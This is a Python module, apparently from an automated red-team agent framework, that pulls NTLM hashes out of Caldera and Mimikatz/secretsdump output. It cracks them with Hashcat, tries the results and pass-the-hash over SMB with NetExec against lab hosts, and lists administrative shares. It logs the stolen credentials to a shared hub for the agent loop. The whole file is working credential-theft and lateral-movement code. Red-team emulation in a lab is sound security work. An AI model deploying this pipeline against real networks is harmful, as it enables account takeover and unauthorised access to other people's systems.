"""HexStrikeIntegration: parse Caldera step output for NTLM hashes,
crack with Hashcat, verify with NetExec, write results to SharedMemoryHub.

Runs crack+verify in a background thread so the agent loop is not blocked.
"""
import re
import threading
from typing import Optional

from red.hexstrike.cracker import HashcatCracker, NetExecVerifier

# ── hash extraction patterns ──────────────────────────────────────────────────

# Mimikatz / secretsdump: user:RID:LMhash:NThash:::
_MIMIKATZ_RE = re.compile(
    r'([\w\.\-]+):\d+:[0-9a-fA-F]{32}:([0-9a-fA-F]{32}):::', re.MULTILINE
)
# Standalone 32-char hex (potential NT hash in various tool outputs)
_STANDALONE_HASH_RE = re.compile(r'\b([0-9a-fA-F]{32})\b')

# LM-empty hash — not useful to crack
_LM_EMPTY = 'aad3b435b51404eeaad3b435b51404ee'


def extract_ntlm_hashes(text: str) -> list[dict]:
    """Return list of {user, nt_hash} dicts parsed from tool output text."""
    found = {}

    # Mimikatz / secretsdump format: highest confidence
    for m in _MIMIKATZ_RE.finditer(text):
        user, nt = m.group(1), m.group(2).lower()
        if nt and nt != '0' * 32:
            found[nt] = found.get(nt) or {'user': user, 'nt_hash': nt}

    # Standalone 32-char hex (lower confidence — only add if not already found)
    for m in _STANDALONE_HASH_RE.finditer(text):
        nt = m.group(1).lower()
        if nt not in found and nt != '0' * 32 and nt != _LM_EMPTY:
            found[nt] = {'user': 'unknown', 'nt_hash': nt}

    return list(found.values())


# ── integration class ─────────────────────────────────────────────────────────

class HexStrikeIntegration:
    """Call after each Caldera step to extract hashes and launch crack+verify.

    Usage in agent_loop:
        hexstrike = HexStrikeIntegration(hub=hub, lab_hosts=lab_hosts)
        hexstrike.process_step(step_output, path_id=0)

    Results appear in the hub as:
        {'kind': 'ntlm_hash',   'value': 'user:NThash'}
        {'kind': 'credential',  'value': 'user:plaintext_password'}
        {'kind': 'smb_access',  'value': 'host user:password  shares=[ADMIN$,C$]'}
    """

    def __init__(self, hub, lab_hosts: tuple, log=print):
        self._hub = hub
        self._lab_hosts = lab_hosts
        self._log = log
        self._seen_hashes: set[str] = set()   # avoid re-cracking same hash
        self._lock = threading.Lock()

    def process_step(self, output: str, path_id: int = 0) -> None:
        """Parse output and launch background crack+verify for new hashes."""
        entries = extract_ntlm_hashes(output)
        new = []
        with self._lock:
            for e in entries:
                if e['nt_hash'] not in self._seen_hashes:
                    self._seen_hashes.add(e['nt_hash'])
                    new.append(e)

        for entry in new:
            if self._hub is not None:
                self._hub.write('ntlm_hash', f"{entry['user']}:{entry['nt_hash']}", path_id)
            self._log(f'[hexstrike] hash found: {entry["user"]}:{entry["nt_hash"][:8]}… → cracking')
            t = threading.Thread(target=self._crack_and_verify,
                                 args=(entry, path_id), daemon=True)
            t.start()

    def _crack_and_verify(self, entry: dict, path_id: int) -> None:
        user, nt_hash = entry['user'], entry['nt_hash']

        # 1. Try to crack the hash
        plaintext = HashcatCracker.crack_ntlm(nt_hash)
        if plaintext:
            self._log(f'[hexstrike] cracked {user}:{nt_hash[:8]}… → {plaintext!r}')
            if self._hub is not None:
                self._hub.write('credential', f'{user}:{plaintext}', path_id)
        else:
            self._log(f'[hexstrike] {nt_hash[:8]}… not in wordlist — trying pass-the-hash')

        # 2. Verify via NetExec SMB against each lab host
        for host in self._lab_hosts:
            if plaintext:
                ok = NetExecVerifier.verify_smb(host, user, password=plaintext)
                label = f'{user}:{plaintext}'
            else:
                ok = NetExecVerifier.verify_smb(host, user, nt_hash=nt_hash)
                label = f'{user}:hash:{nt_hash[:8]}…'

            if ok:
                self._log(f'[hexstrike] SMB access confirmed: {host}  {label}')
                shares = NetExecVerifier.enum_shares(
                    host, user,
                    password=plaintext if plaintext else None,
                    nt_hash=None if plaintext else nt_hash,
                )
                share_str = ','.join(shares) if shares else 'none'
                if self._hub is not None:
                    self._hub.write('smb_access',
                                    f'{host} {label}  shares=[{share_str}]', path_id)
            else:
                self._log(f'[hexstrike] SMB failed: {host}  {label}')
